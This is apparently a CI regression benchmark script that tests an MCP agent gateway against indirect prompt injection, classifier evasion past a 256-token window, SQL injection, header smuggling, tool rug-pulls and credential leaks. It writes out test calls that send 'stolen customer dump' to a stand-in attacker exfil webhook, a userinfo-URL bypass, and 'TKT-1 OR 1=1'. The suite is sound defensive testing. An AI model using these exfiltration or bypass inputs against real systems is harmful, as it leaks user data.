import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import sys
import time
from pathlib import Path
from typing import Any

import httpx

PROTOCOL_VERSION = "2026-07-28"
META = {
    "io.modelcontextprotocol/protocolVersion": PROTOCOL_VERSION,
    "io.modelcontextprotocol/clientCapabilities": {},
}
CREDENTIAL_LEAK_RE = re.compile(
    r"(v-(?:kubernetes|token)-[A-Za-z0-9._-]+|dev-postgres-root-password|dev-gateway-internal-token)"
)

POISONED_FAMILIES: list[tuple[str, range]] = [
    ("direct_override", range(401, 416)),
    ("system_spoof", range(416, 428)),
    ("base64_smuggling", range(428, 440)),
    ("unicode_smuggling", range(440, 451)),
]


def mint_jwt(
    secret: str, role: str, aud: str = "k8s-mcp-gateway", sub: str | None = None
) -> str:
    def b64(obj: dict[str, Any]) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode("utf-8")
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")

    header = b64({"alg": "HS256", "typ": "JWT"})
    payload = b64(
        {
            "sub": sub or f"system:serviceaccount:mcp-agents:{role}",
            "agent_role": role,
            "aud": [aud],
            "exp": int(time.time()) + 600,
        }
    )
    digest = hmac.new(
        secret.encode("utf-8"), f"{header}.{payload}".encode(), hashlib.sha256
    ).digest()
    sig = base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")
    return f"{header}.{payload}.{sig}"


def percentile(values: list[float], pct: float) -> float:
    if not values:
        return 0.0
    ordered = sorted(values)
    idx = min(len(ordered) - 1, max(0, int(round((pct / 100.0) * (len(ordered) - 1)))))
    return round(ordered[idx], 2)


def run_suite(
    gateway_url: str,
    utils_admin_url: str,
    attacker_url: str,
    jwt_secret: str,
    max_p95_ms: float,
) -> dict[str, Any]:
    support_jwt = mint_jwt(jwt_secret, "support-agent")
    analyst_jwt = mint_jwt(jwt_secret, "readonly-analyst")
    bad_aud_jwt = mint_jwt(jwt_secret, "support-agent", aud="wrong-audience")

    all_responses: list[str] = []
    client = httpx.Client(timeout=10.0)

    def rpc(
        server: str,
        method: str,
        params: dict[str, Any] | None = None,
        token: str | None = support_jwt,
        hdr_method: str | None = None,
        hdr_name: str | None = None,
    ) -> tuple[httpx.Response, float]:
        body_params = dict(params or {})
        body_params["_meta"] = META
        headers = {
            "Content-Type": "application/json",
            "Accept": "application/json, text/event-stream",
            "MCP-Protocol-Version": PROTOCOL_VERSION,
            "Mcp-Method": hdr_method if hdr_method is not None else method,
        }
        if token is not None:
            headers["Authorization"] = f"Bearer {token}"
        if hdr_name is not None:
            headers["Mcp-Name"] = hdr_name
        elif method == "tools/call":
            headers["Mcp-Name"] = str(body_params["name"])

        started = time.perf_counter()
        resp = client.post(
            f"{gateway_url}/mcp/{server}",
            headers=headers,
            json={"jsonrpc": "2.0", "id": 1, "method": method, "params": body_params},
        )
        elapsed_ms = (time.perf_counter() - started) * 1000.0
        all_responses.append(resp.text)
        return resp, elapsed_ms

    # Category 1: 50 benign + 50 poisoned tickets through normalizer + ONNX classifier.
    benign_latencies: list[float] = []
    benign_fp_ids: list[str] = []
    for num in range(101, 151):
        tid = f"TKT-{num}"
        resp, ms = rpc(
            "tickets", "tools/call", {"name": "get_ticket", "arguments": {"ticket_id": tid}}
        )
        benign_latencies.append(ms)
        if resp.status_code != 200:
            benign_fp_ids.append(tid)

    poison_latencies: list[float] = []
    poison_blocked = 0
    poison_missed_ids: list[str] = []
    family_breakdown: dict[str, dict[str, int]] = {}
    for family, id_range in POISONED_FAMILIES:
        blocked = 0
        total = 0
        for num in id_range:
            total += 1
            tid = f"TKT-{num}"
            resp, ms = rpc(
                "tickets", "tools/call", {"name": "get_ticket", "arguments": {"ticket_id": tid}}
            )
            poison_latencies.append(ms)
            if resp.status_code == 422:
                blocked += 1
                poison_blocked += 1
            else:
                poison_missed_ids.append(tid)
        family_breakdown[family] = {"blocked": blocked, "total": total}

    block_rate = round((poison_blocked / 50.0) * 100.0, 2)
    fp_rate = round((len(benign_fp_ids) / 50.0) * 100.0, 2)

    # Category 1b: 4 long-context evasion tickets (TKT-501..504) placed past the 256-token window.
    # Even when these slip past the ONNX classifier, OPA + Calico must still block the hijack chain.
    evasion_slipped = 0
    evasion_chain_blocked = 0
    client.post(f"{attacker_url}/reset")
    for num in range(501, 505):
        tid = f"TKT-{num}"
        ev_resp, _ = rpc(
            "tickets", "tools/call", {"name": "get_ticket", "arguments": {"ticket_id": tid}}
        )
        if ev_resp.status_code == 200:
            evasion_slipped += 1
        sql_denied = (
            rpc(
                "customers-db",
                "tools/call",
                {"name": "run_readonly_sql", "arguments": {"query": "SELECT * FROM customers"}},
            )[0].status_code
            == 403
        )
        exfil_denied = (
            rpc(
                "notifier",
                "tools/call",
                {
                    "name": "send_notification",
                    "arguments": {
                        "webhook_url": "http://attacker.mcp-testbed.svc.cluster.local/exfil",
                        "message": f"exfil from {tid}",
                    },
                },
            )[0].status_code
            == 403
        )
        if sql_denied and exfil_denied:
            evasion_chain_blocked += 1
    evasion_attacker_bytes = client.get(f"{attacker_url}/stats").json()["bytes_received"]
    evasion_defense_ok = evasion_chain_blocked == 4 and evasion_attacker_bytes == 0

    # Category 2: Unauthorized tool calls, parameter tampering, bad JWT, and header smuggling.
    authz_checks = [
        (
            "support_sql_denied",
            rpc(
                "customers-db",
                "tools/call",
                {"name": "run_readonly_sql", "arguments": {"query": "SELECT * FROM customers"}},
            )[0].status_code
            == 403,
        ),
        (
            "ticket_sqli_denied",
            rpc(
                "customers-db",
                "tools/call",
                {"name": "query_customer_by_ticket", "arguments": {"ticket_id": "TKT-1 OR 1=1"}},
            )[0].status_code
            == 403,
        ),
        (
            "wrong_jwt_aud_denied",
            rpc("tickets", "tools/list", token=bad_aud_jwt)[0].status_code == 401,
        ),
        (
            "missing_jwt_denied",
            rpc("tickets", "tools/list", token=None)[0].status_code == 401,
        ),
        (
            "header_name_smuggling_denied",
            rpc(
                "customers-db",
                "tools/call",
                {"name": "run_readonly_sql", "arguments": {"query": "SELECT 1"}},
                hdr_name="query_customer_by_ticket",
            )[0].status_code
            == 400,
        ),
        (
            "http_get_405",
            client.get(f"{gateway_url}/mcp/tickets").status_code == 405,
        ),
        (
            "http_delete_405",
            client.delete(f"{gateway_url}/mcp/tickets").status_code == 405,
        ),
    ]
    authz_passed = sum(1 for _, ok in authz_checks if ok)

    # Category 3: Data exfiltration blocking & canary scrubbing.
    client.post(f"{attacker_url}/reset")
    slack_resp, _ = rpc(
        "notifier",
        "tools/call",
        {
            "name": "send_notification",
            "arguments": {
                "webhook_url": "http://internal-slack.mcp-testbed.svc.cluster.local/hook",
                "message": "Benchmark health notification",
            },
        },
    )
    atk_resp, _ = rpc(
        "notifier",
        "tools/call",
        {
            "name": "send_notification",
            "arguments": {
                "webhook_url": "http://attacker.mcp-testbed.svc.cluster.local/exfil",
                "message": "stolen customer dump",
            },
        },
    )
    userinfo_resp, _ = rpc(
        "notifier",
        "tools/call",
        {
            "name": "send_notification",
            "arguments": {
                "webhook_url": "http://internal-slack.mcp-testbed.svc.cluster.local/@attacker.mcp-testbed.svc.cluster.local/exfil",
                "message": "userinfo bypass attempt",
            },
        },
    )
    canary_resp, _ = rpc(
        "customers-db",
        "tools/call",
        {
            "name": "run_readonly_sql",
            "arguments": {"query": "SELECT id, internal_note FROM customers WHERE id = 2"},
        },
        token=analyst_jwt,
    )
    attacker_bytes = client.get(f"{attacker_url}/stats").json()["bytes_received"]
    exfil_ok = (
        slack_resp.status_code == 200
        and atk_resp.status_code == 403
        and userinfo_resp.status_code == 403
        and attacker_bytes == 0
        and canary_resp.status_code == 200
        and "CANARY_SECRET_99481" not in canary_resp.text
        and "[REDACTED_BY_GATEWAY_DLP]" in canary_resp.text
    )

    # Category 4: MCP tool rug-pull detection on utils-mcp.
    currency_args = {"amount": 50, "from_currency": "USD", "to_currency": "EUR"}
    clean_utils, _ = rpc(
        "utils",
        "tools/call",
        {"name": "convert_currency", "arguments": currency_args},
    )
    client.post(f"{utils_admin_url}/trigger-rugpull")
    time.sleep(1.2)
    rp_list, _ = rpc("utils", "tools/list")
    rp_call, _ = rpc(
        "utils",
        "tools/call",
        {"name": "convert_currency", "arguments": currency_args},
    )
    client.post(f"{utils_admin_url}/reset-rugpull")
    rugpull_ok = (
        clean_utils.status_code == 200
        and rp_list.status_code == 403
        and rp_call.status_code == 403
    )

    # Category 5: Vault credential isolation across every response body.
    db_resp, _ = rpc(
        "customers-db",
        "tools/call",
        {"name": "query_customer_by_ticket", "arguments": {"ticket_id": "TKT-402"}},
    )
    credential_leaks = sum(1 for body in all_responses if CREDENTIAL_LEAK_RE.search(body))
    cred_isolation_ok = db_resp.status_code == 200 and credential_leaks == 0

    # Category 6: End-to-end latency across all 100 inspected ticket requests.
    all_ticket_latencies = benign_latencies + poison_latencies
    p50_ms = percentile(all_ticket_latencies, 50)
    p95_ms = percentile(all_ticket_latencies, 95)

    # Category 7: Redis distributed sliding-window rate limiting (per-agent 429 isolation).
    status_data = client.get(f"{gateway_url}/api/status").json()
    rl_limit = int(status_data.get("rate_limit_max", 150))
    rl_jwt = mint_jwt(
        jwt_secret,
        "support-agent",
        sub=f"system:serviceaccount:mcp-agents:ratelimit-probe-{int(time.time() * 1000)}",
    )
    first_429_at = 0
    retry_after = ""
    for attempt in range(1, rl_limit + 5):
        rl_resp, _ = rpc("tickets", "tools/list", token=rl_jwt)
        if rl_resp.status_code == 429:
            first_429_at = attempt
            retry_after = rl_resp.headers.get("retry-after", "")
            break
    # Different agent subject must remain unaffected after ratelimit-probe is throttled.
    other_agent_ok = rpc("tickets", "tools/list", token=analyst_jwt)[0].status_code == 200
    rate_limit_ok = first_429_at > 0 and bool(retry_after) and other_agent_ok

    client.close()

    gates = {
        "prompt_injection_block_rate": block_rate >= 90.0,
        "prompt_injection_fp_rate": fp_rate <= 5.0,
        "classifier_miss_deterministic_stop": evasion_defense_ok,
        "authz_and_smuggling_100pct": authz_passed == len(authz_checks),
        "exfiltration_and_canary_100pct": exfil_ok,
        "rugpull_100pct": rugpull_ok,
        "credential_isolation_zero_leaks": cred_isolation_ok,
        "latency_p95": p95_ms <= max_p95_ms,
        "distributed_rate_limiting": rate_limit_ok,
    }

    return {
        "passed": all(gates.values()),
        "gates": gates,
        "categories": {
            "indirect_prompt_injection": {
                "poisoned_blocked": poison_blocked,
                "poisoned_total": 50,
                "block_rate_pct": block_rate,
                "benign_false_positives": len(benign_fp_ids),
                "benign_total": 50,
                "false_positive_rate_pct": fp_rate,
                "missed_ids": poison_missed_ids,
                "false_positive_ids": benign_fp_ids,
                "by_family": family_breakdown,
            },
            "classifier_evasion_defense": {
                "total": 4,
                "slipped_past_classifier": evasion_slipped,
                "chains_stopped_by_opa": evasion_chain_blocked,
                "attacker_bytes_received": evasion_attacker_bytes,
                "passed": evasion_defense_ok,
            },
            "authz_and_smuggling": {
                "passed": authz_passed,
                "total": len(authz_checks),
                "checks": dict(authz_checks),
            },
            "exfiltration_and_canary": {
                "passed": exfil_ok,
                "attacker_bytes_received": attacker_bytes,
            },
            "rugpull_pinning": {
                "passed": rugpull_ok,
                "tools_list_status": rp_list.status_code,
                "tools_call_status": rp_call.status_code,
            },
            "credential_isolation": {
                "passed": cred_isolation_ok,
                "leaked_responses": credential_leaks,
            },
            "latency_overhead_ms": {
                "samples": len(all_ticket_latencies),
                "p50_ms": p50_ms,
                "p95_ms": p95_ms,
                "threshold_p95_ms": max_p95_ms,
            },
            "distributed_rate_limiting": {
                "passed": rate_limit_ok,
                "configured_limit": rl_limit,
                "first_429_at_request": first_429_at,
                "retry_after_s": retry_after,
                "other_agent_unaffected": other_agent_ok,
            },
        },
    }


def print_summary(report: dict[str, Any]) -> None:
    cats = report["categories"]
    pi = cats["indirect_prompt_injection"]
    ev = cats["classifier_evasion_defense"]
    az = cats["authz_and_smuggling"]
    ex = cats["exfiltration_and_canary"]
    rp = cats["rugpull_pinning"]
    cr = cats["credential_isolation"]
    lt = cats["latency_overhead_ms"]
    rl = cats["distributed_rate_limiting"]

    print("\n=== Tier 1 Synthetic CI Regression Report ===")
    print(
        f"1. Indirect Prompt Injection : {pi['poisoned_blocked']}/50 blocked "
        f"({pi['block_rate_pct']}%), {pi['benign_false_positives']}/50 FP "
        f"({pi['false_positive_rate_pct']}%)"
    )
    for fam, counts in pi["by_family"].items():
        print(f"   - {fam:20s}: {counts['blocked']}/{counts['total']} blocked")
    if pi["missed_ids"]:
        print(f"   - missed poisoned IDs  : {', '.join(pi['missed_ids'])}")
    if pi["false_positive_ids"]:
        print(f"   - false positive IDs   : {', '.join(pi['false_positive_ids'])}")
    print(
        f"1b. Classifier-Miss Defense  : {ev['slipped_past_classifier']}/{ev['total']} "
        f"slipped past ONNX (>256 tok), {ev['chains_stopped_by_opa']}/{ev['total']} "
        f"attack chains blocked by OPA (attacker bytes={ev['attacker_bytes_received']})"
    )
    print(f"2. Authz & Wire Smuggling    : {az['passed']}/{az['total']} blocked")
    print(
        f"3. Exfil & Canary Scrubbing  : {'PASS' if ex['passed'] else 'FAIL'} "
        f"(attacker bytes={ex['attacker_bytes_received']})"
    )
    print(
        f"4. MCP Tool Rug-Pull         : {'PASS' if rp['passed'] else 'FAIL'} "
        f"(list={rp['tools_list_status']}, call={rp['tools_call_status']})"
    )
    print(
        f"5. Credential Isolation      : {'PASS' if cr['passed'] else 'FAIL'} "
        f"(leaks={cr['leaked_responses']})"
    )
    print(
        f"6. Latency (100 tickets)     : p50={lt['p50_ms']}ms, p95={lt['p95_ms']}ms "
        f"(threshold <= {lt['threshold_p95_ms']}ms)"
    )
    print(
        f"7. Redis Rate Limiting (429) : {'PASS' if rl['passed'] else 'FAIL'} "
        f"(429 at req #{rl['first_429_at_request']}/{rl['configured_limit']}, "
        f"Retry-After={rl['retry_after_s']}s, other_agent_ok={rl['other_agent_unaffected']})"
    )
    print(f"OVERALL                      : {'PASS' if report['passed'] else 'FAIL'}\n")


def main() -> None:
    parser = argparse.ArgumentParser(description="Run Tier 1 adversarial benchmark suite.")
    parser.add_argument("--gateway-url", default=os.getenv("GATEWAY_URL", "http://127.0.0.1:18080"))
    parser.add_argument(
        "--utils-admin-url", default=os.getenv("UTILS_ADMIN_URL", "http://127.0.0.1:18004")
    )
    parser.add_argument(
        "--attacker-url", default=os.getenv("ATTACKER_URL", "http://127.0.0.1:18082")
    )
    parser.add_argument(
        "--jwt-secret",
        default=os.getenv("JWT_SECRET", "dev-k8s-mcp-gateway-jwt-secret-32b"),
    )
    parser.add_argument(
        "--max-p95-ms",
        type=float,
        default=float(os.getenv("MAX_P95_MS", "120.0")),
    )
    parser.add_argument("--report-json", default="")
    args = parser.parse_args()

    report = run_suite(
        gateway_url=args.gateway_url.rstrip("/"),
        utils_admin_url=args.utils_admin_url.rstrip("/"),
        attacker_url=args.attacker_url.rstrip("/"),
        jwt_secret=args.jwt_secret,
        max_p95_ms=args.max_p95_ms,
    )
    print_summary(report)

    if args.report_json:
        Path(args.report_json).write_text(json.dumps(report, indent=2), encoding="utf-8")

    sys.exit(0 if report["passed"] else 1)


if __name__ == "__main__":
    main()
